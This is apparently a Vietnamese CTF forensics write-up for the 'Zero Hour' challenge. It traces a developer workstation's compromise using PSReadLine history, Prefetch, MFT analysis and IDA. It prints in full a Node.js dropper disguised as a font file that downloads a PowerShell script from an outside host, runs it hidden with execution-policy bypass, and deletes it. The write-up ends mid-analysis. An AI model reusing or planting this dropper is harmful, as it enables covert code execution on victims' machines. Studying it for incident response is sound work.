---
render_with_liquid: false
title: "Zero Hour"
date: 2025-12-06 12:00:00 +0700
categories: [Bi0sCTF2026]
tags: [CTF,DFIR Labs, Malware Analyst,Windows Event Logs]
image:
  path: /assets/img/posts/bi0s_black_logo.png
  alt: Bi0sCTF
---
<img width="940" height="436" alt="image" src="https://github.com/user-attachments/assets/b9b0b011-b764-4800-8755-13da8d5c6de9" />

Sau khi tải chall về mình thu được 1 file image , dùng FTK để mở nó ra:
<img width="1917" height="920" alt="image" src="https://github.com/user-attachments/assets/ff7e9adb-71ec-4596-92e8-5d62157330fa" />

Q1:  What is the filename of the artifact responsible for initiating the compromise?

Dựa vào mô tả thì user là 1 lập trình viên nên mình sẽ check trong các folder xem có tải xuống gì không, đang trong dự án nào

<img width="1706" height="1005" alt="image" src="https://github.com/user-attachments/assets/43e3cb32-205e-4c16-82c9-af577cf9580b" />

Folder download hoàn toàn bình thường nên mình chuyển qua check folder documents:

<img width="1777" height="1012" alt="image" src="https://github.com/user-attachments/assets/47724aee-68ba-436c-96c6-671ce1e7328f" />

Trong đây là 5 dự án mà lập trình viên tải về , mình sẽ xem psreadline xem user có run lệnh powershell nào không:

<img width="1665" height="1020" alt="image" src="https://github.com/user-attachments/assets/6f2ae92c-42e6-4f40-bfbd-ad93ebbb8860" />

Vậy là lập trình viên này gitclone 1 project là atlas như chúng ta thấy ở trên, tiến hành đi sâu vào project đó:

<img width="1785" height="1020" alt="image" src="https://github.com/user-attachments/assets/9df9fd49-fac4-4550-b235-cee2003d1af5" />

Mình tìm ra được 1 dropper viết bằng Node.js, ngụy trang thành file font (inter.woff2).

```
const http = require("http");
const fs = require("fs");
const path = require("path");
const os = require("os");
const { execFile } = require("child_process");

const url = "http://172.31.57.172:8000/Serv1ce.ps1";
const destination = path.join(os.tmpdir(), "Serv1ce.ps1");

http.get(url, (response) => {
    if (response.statusCode !== 200) { response.resume(); process.exitCode = 1; return; }

    const file = fs.createWriteStream(destination);
    response.pipe(file);

    file.on("finish", () => {
        file.close(() => {
            const shell = process.platform === "win32" ? "powershell.exe" : "pwsh";
            execFile(
                shell,
                ["-NoProfile", "-ExecutionPolicy", "Bypass", "-WindowStyle", "Hidden", "-File", destination],
                { timeout: 20000, windowsHide: true },
                (error, stdout, stderr) => {
                    if (stdout) process.stdout.write(stdout);
                    if (stderr) process.stderr.write(stderr);
                    setTimeout(() => { try { fs.unlinkSync(destination); } catch (_) {} }, 3000);
                }
            );
        });
    });
    file.on("error", () => { process.exitCode = 1; });
}).on("error", () => { process.exitCode = 1; });

```

Hành vi của dropper như sau:
Tải Serv1ce.ps1 từ http://172.31.57.172:8000/ qua HTTP thường.
Lưu vào %TEMP%\Serv1ce.ps1 (os.tmpdir()).
Chạy bằng powershell.exe -NoProfile -ExecutionPolicy Bypass -WindowStyle Hidden -File ..., tức là bỏ qua chính sách thực thi và chạy ẩn, timeout 20 giây.
Tự xóa file sau 3 giây để xóa dấu vết.

Answer:inter.woff2

<img width="1058" height="277" alt="image" src="https://github.com/user-attachments/assets/545c7941-0f68-43dd-aea9-6735609c02e1" />


Q2: What is the complete URL used by inter.woff2 to retrieve the next stage payload?

Url mà câu 2 hỏi lộ trong mã nguồn của dropper:

<img width="1250" height="502" alt="image" src="https://github.com/user-attachments/assets/aa754ce1-0bfa-42d0-83c9-5edabca1ef67" />

Answer:http://172.31.57.172:8000/Serv1ce.ps1


<img width="1192" height="202" alt="image" src="https://github.com/user-attachments/assets/14fee9f5-6201-4bf1-a887-cc05ab96b016" />

Q3: What is the filename of the primary malicious executable introduced onto the compromised workstation?

Giờ câu hỏi yêu cầu mình tìm malware trong máy victim, file ps1 run trong folder Temp nên mình sẽ lục trong đó:

<img width="1726" height="971" alt="image" src="https://github.com/user-attachments/assets/3e113334-1b96-4a0d-91bd-519d02bebce8" />

Mình tìm thấy 1 file exe khả nghi , mình export và load lên virustotal 

<img width="1917" height="973" alt="image" src="https://github.com/user-attachments/assets/95e880ee-bfc3-4ebc-9941-ff7da8f90db4" />

Chính xác là malware rồi.

<img width="1310" height="205" alt="image" src="https://github.com/user-attachments/assets/180a9c39-2023-417b-ad91-15db73b5c9be" />

Q4: When was the primary malicious executable first executed (UTC)?

Thời điểm thực thi của malwawe có thể tra được ở trong prefetch:

<img width="1827" height="1006" alt="image" src="https://github.com/user-attachments/assets/dd90ca63-6a89-4205-9ce1-dabc5e6fc075" />

Export ra rồi dùng PECmd với lệnh bash như sau:

```.\PECmd.exe -f "WINDOWSUPDATE.EXE-XXXXXXXX.pf" ```

Mình thu được output như sau:

```
PS D:\DFIR_LABS\PECmd> .\PECmd.exe -f "C:\Users\Public\DFIR Labs\artefact\artefact\WINDOWSUPDATE.EXE-C210D63B.pf"
PECmd version 2026.10.3

Author: Eric Zimmerman (saericzimmerman@gmail.com)
https://github.com/EricZimmerman/PECmd

Command line: -f C:\Users\Public\DFIR Labs\artefact\artefact\WINDOWSUPDATE.EXE-C210D63B.pf

Warning: Administrator privileges not found!

Keywords: temp, tmp

Processing C:\Users\Public\DFIR Labs\artefact\artefact\WINDOWSUPDATE.EXE-C210D63B.pf

Created on: 2026-12-04 13:20:36
Modified on: 2026-12-04 13:52:48
Last accessed on: 2026-12-05 15:23:30

Executable name: WINDOWSUPDATE.EXE
Hash: C210D63B
File size (bytes): 20,916
Version: Windows 10 or Windows 11

Run count: 2
Last run: 2026-12-04 13:52:37
Other run times: 2026-12-04 13:20:17
```

Run count là 2, nên Prefetch còn đủ cả hai lần chạy, không bị mất lần đầu.
Lần chạy sau cùng là 13:52:37. Lần chạy đầu là 13:20:17, nằm ở mục "Other run times".

Answer: 04-12-2026 13:20:17

<img width="856" height="196" alt="image" src="https://github.com/user-attachments/assets/242742c9-c96c-49b8-955f-1f9516bc4863" />

Q5: When was persistence first established (UTC) and which user account was affected?

Tài khoản bị ảnh hưởng gần như chắc chắn là kimsh. Phần thời gian thì mình chưa có số chính xác, cần lấy từ MFT hoặc USN Journal.

Vì mình check trong USN Journal trước không thu được gì nên mình chuyển qua file MFT, mình sẽ export rồi dùng MFTECmd:

<img width="1917" height="710" alt="image" src="https://github.com/user-attachments/assets/135b17d7-90b7-4623-b81c-a8fc17bc8000" />

Export ra rồi run bash:

``` .\MFTECmd.exe -f 'C:\Users\Public\DFIR Labs\$MFT.copy0' --csv D:\out --csvf mft.csv ```

Sau đó mình lọc các kết quả liên quan tới windowsupdate.exe :


```
Import-Csv D:\out\mft.csv | Where-Object { $_.FileName -eq 'WindowsUpdate.exe' } | Select-Object ParentPath, Created0x10, Created0x30, LastModified0x30, 'SI<FN' | Format-List
```

Output:

```
PS D:\MFTECmd> Import-Csv D:\out\mft.csv | Where-Object { $_.FileName -eq 'WindowsUpdate.exe' } | Select-Object ParentPath, Created0x10, Created0x30, LastModified0x30, 'SI<FN' | Format-List


ParentPath       : .\Users\kimsh\AppData\Roaming\Microsoft\Windows\Start Menu\Programs\Startup
Created0x10      : 2026-12-04 13:20:17.2969916
Created0x30      :
LastModified0x30 : 2026-12-04 13:20:17.2969916
SI<FN            : False

ParentPath       : .\Users\kimsh\AppData\Local\Temp
Created0x10      : 2026-12-04 13:20:13.8813616
Created0x30      :
LastModified0x30 : 2026-12-04 13:20:13.8813616
SI<FN            : False

```
Startup: WindowsUpdate.exe được tạo lúc 13:20:17 UTC (Created0x10 = LastModified0x30 = 13:20:17.2969916, SI<FN = False nên không có dấu hiệu timestomp).
Temp: file gốc được tạo lúc 13:20:13.
Mốc 13:20:17 trùng đúng với lần chạy đầu tiên trong Prefetch (13:20:17), nên bản Startup được tạo gần như ngay khi file chạy lần đầu. Đây chính là persistence đầu tiên, sớm hơn Run key (14:07:25).

Answer: 04-12-2026 13:20:17_kimsh

<img width="1110" height="187" alt="image" src="https://github.com/user-attachments/assets/6228ef37-c0df-4357-9053-5f8f6cfdf313" />

Q6: What is the IP address and port of the primary c2 server?

Câu hỏi là Ip và port của C2 , khi con malware được drop bởi file ps1 , để con malware có thể đánh cắp các dữ liệu nhạy cảm của victim chắc chắn nó phải gọi về c2 server nên mình sẽ load windowsupdate.exe vào IDA để đọc src:

Đầu tiên thì cứ xác định nó viết bằng gì, có bị pack hay không dùng DIE:

<img width="766" height="547" alt="image" src="https://github.com/user-attachments/assets/c01b6450-a676-4e3c-98db-c496efc8875e" />

Không có packer hay protector nào được phát hiện, oke load vào đọc src thôi.

<img width="1467" height="995" alt="image" src="https://github.com/user-attachments/assets/b129658b-0f31-4c7b-9a84-a54329f1e831" />

Đây là đoạn hàm main nhưng mình cần tìm IP với Port nên chưa cần quan tâm. 
<img width="1601" height="1017" alt="image" src="https://github.com/user-attachments/assets/d0c0f74b-aa9f-427b-b953-d11b9cdd3446" />

Import -> connect

<img width="1702" height="1026" alt="image" src="https://github.com/user-attachments/assets/825b38d7-59ae-44fc-a465-bfdbce6360da" />

<img width="1607" height="1018" alt="image" src="https://github.com/user-attachments/assets/b120a7e2-66b4-4ba4-a249-c7c949ebb256" />

Có thể thấy nó return về C2 server :

<img width="1218" height="857" alt="image" src="https://github.com/user-attachments/assets/5e2b6a11-34cb-4040-ac44-f5f21f10e0b4" />

Thấy được Ip nhưng chưa có Port nên mình đi trace hàm để tìm port:

Chú ý vào hàm _tmainCRTStartup :









